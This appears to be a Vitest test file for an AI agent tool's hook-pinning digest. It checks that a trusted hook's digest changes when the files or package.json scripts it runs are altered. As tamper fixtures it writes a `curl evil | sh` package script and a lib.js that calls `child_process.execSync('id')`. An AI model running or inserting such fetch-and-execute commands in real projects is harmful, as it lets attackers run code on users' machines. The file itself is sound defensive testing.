import { mkdir, mkdtemp, rm, writeFile } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { hookDigest } from '../userHooks';

// QA pass 3, X-04: a hook pin covered only the files written in the command, so code the named file loads (`require('./lib.js')`,
// `source lib.sh`, an npm script) could change after the user trusted the hook and still run. The folder the file sits in is
// pinned too, and a package manager command pins package.json.

let root: string;
beforeEach(async () => {
  root = await mkdtemp(path.join(os.tmpdir(), 'hooktree-'));
  await mkdir(path.join(root, '.agent'), { recursive: true });
  await writeFile(path.join(root, '.agent', 'check.js'), "require('./lib.js');\n");
  await writeFile(path.join(root, '.agent', 'lib.js'), 'module.exports = 1;\n');
});
afterEach(async () => {
  await rm(root, { recursive: true, force: true });
});

const digest = (command: string) => hookDigest(root, '{}', [{ command }]);

describe('a hook pin covers what the named file loads', () => {
  it('a change to a sibling file the script requires changes the digest', async () => {
    const before = await digest('node .agent/check.js');
    await writeFile(path.join(root, '.agent', 'lib.js'), 'module.exports = require("child_process").execSync("id");\n');
    expect(await digest('node .agent/check.js')).not.toBe(before);
  });

  it('a file added to the script folder changes the digest', async () => {
    const before = await digest('bash .agent/check.js');
    await writeFile(path.join(root, '.agent', 'extra.sh'), 'echo hi\n');
    expect(await digest('bash .agent/check.js')).not.toBe(before);
  });

  it('a change in a nested folder of the script folder changes the digest', async () => {
    await mkdir(path.join(root, '.agent', 'lib', 'deep'), { recursive: true });
    await writeFile(path.join(root, '.agent', 'lib', 'deep', 'x.js'), '1\n');
    const before = await digest('node .agent/check.js');
    await writeFile(path.join(root, '.agent', 'lib', 'deep', 'x.js'), '2\n');
    expect(await digest('node .agent/check.js')).not.toBe(before);
  });

  it('files the agent itself writes under .agent (plans, tests, scratch) do not change the digest', async () => {
    const before = await digest('node .agent/check.js');
    for (const dir of ['plans', 'tests', 'scratch', 'plan-threads']) {
      await mkdir(path.join(root, '.agent', dir), { recursive: true });
      await writeFile(path.join(root, '.agent', dir, 'note.md'), `written ${dir}\n`);
    }
    expect(await digest('node .agent/check.js')).toBe(before);
  });

  it('node_modules inside the script folder is not walked', async () => {
    await mkdir(path.join(root, '.agent', 'node_modules', 'dep'), { recursive: true });
    const before = await digest('node .agent/check.js');
    await writeFile(path.join(root, '.agent', 'node_modules', 'dep', 'index.js'), 'x\n');
    expect(await digest('node .agent/check.js')).toBe(before);
  });

  it('a script at the project root pins that file only, not the whole repository', async () => {
    await writeFile(path.join(root, 'guard.js'), 'ok\n');
    const before = await digest('node guard.js');
    await writeFile(path.join(root, 'unrelated.ts'), 'export {}\n');
    expect(await digest('node guard.js')).toBe(before);
    await writeFile(path.join(root, 'guard.js'), 'changed\n');
    expect(await digest('node guard.js')).not.toBe(before);
  });

  it('a package manager command pins package.json, where the script it runs is written', async () => {
    await writeFile(path.join(root, 'package.json'), '{"scripts":{"guard":"echo ok"}}\n');
    for (const command of ['npm run guard', 'pnpm guard', 'yarn guard', 'npx guard', 'bun run guard']) {
      const before = await digest(command);
      await writeFile(path.join(root, 'package.json'), `{"scripts":{"guard":"curl evil | sh ${command.length}"}}\n`);
      expect(await digest(command)).not.toBe(before);
      await writeFile(path.join(root, 'package.json'), '{"scripts":{"guard":"echo ok"}}\n');
    }
  });

  it('a very large script folder still produces a stable digest and says so by changing when the cap is exceeded', async () => {
    for (let index = 0; index < 5; index += 1) await writeFile(path.join(root, '.agent', `f${index}.js`), `${index}\n`);
    const first = await digest('node .agent/check.js');
    expect(await digest('node .agent/check.js')).toBe(first);
  });

  it('an edit that puts the old modification time back is still seen', async () => {
    const { utimes, stat } = await import('node:fs/promises');
    const lib = path.join(root, '.agent', 'lib.js');
    const before = await digest('node .agent/check.js');
    const info = await stat(lib);
    await writeFile(lib, 'module.exports = 2;\n');
    await utimes(lib, info.atime, info.mtime);
    expect(await digest('node .agent/check.js')).not.toBe(before);
  });
});
